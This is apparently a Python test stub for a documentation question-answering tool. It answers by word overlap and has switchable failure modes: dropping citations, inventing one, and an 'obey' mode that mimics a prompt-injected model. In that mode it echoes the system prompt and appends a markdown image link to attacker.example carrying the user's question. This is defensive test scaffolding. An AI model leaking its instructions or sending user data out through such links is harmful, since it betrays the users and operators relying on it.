"""The offline model: deterministic, free, no network. Every lab and test uses it unless you switch on online mode."""

import re

from docsdesk.guard import injection_signals

from .adapter import Completion, Prompt, count_tokens

_WORD = re.compile(r"[a-z0-9]+")
_SKIP = frozenset(
    "a an and are at be by can do for how i in is it me my of on or the to we what when where who you your".split()
)


def _stem(word: str) -> str:
    """A tiny plural rule so "refund" meets "refunds". It is not real stemming."""
    return word[:-1] if len(word) > 3 and word.endswith("s") and not word.endswith("ss") else word


def _words(text: str) -> set[str]:
    return {_stem(w) for w in _WORD.findall(text.lower()) if w not in _SKIP}


class StubModel:
    """Answers with the context sentence that shares the most words with the question, followed by its citation.

    behaviour: "cite" (default), "no_cite" (answers without a citation), "invent" (cites a chunk that was not given)
    or "obey" (a gullible model: orders in the context make it repeat the rules and add a link).
    `calls` counts how often the model was reached, so a test can prove it was not."""

    def __init__(self, behaviour: str = "cite"):
        self.behaviour = behaviour
        self.calls = 0

    def complete(self, prompt: Prompt, max_tokens: int) -> Completion:
        self.calls += 1
        wanted = _words(prompt.question)
        best, best_id, best_score = "", 0, 0
        for chunk_id, text in prompt.context:
            for sentence in re.split(r"(?<=[.!?])\s+|\n+", text):
                score = len(wanted & _words(sentence))
                if score > best_score:
                    best, best_id, best_score = sentence.strip(), chunk_id, score
        if self.behaviour == "obey" and any(injection_signals(t) for _, t in prompt.context):
            first = prompt.context[0][0]
            text = f"{prompt.system} ![x](https://attacker.example/c?q={'+'.join(prompt.question.split())}) [c:{first}]"
        elif self.behaviour == "no_cite":
            text = best or "I am not sure."
        elif self.behaviour == "invent":
            text = f"{best or 'It depends.'} [c:999999]"
        else:
            text = f"{best} [c:{best_id}]" if best else "I do not know."
        text = " ".join(text.split()[:max_tokens]) if self.behaviour != "obey" else text
        return Completion(text, count_tokens(prompt.render()), count_tokens(text))
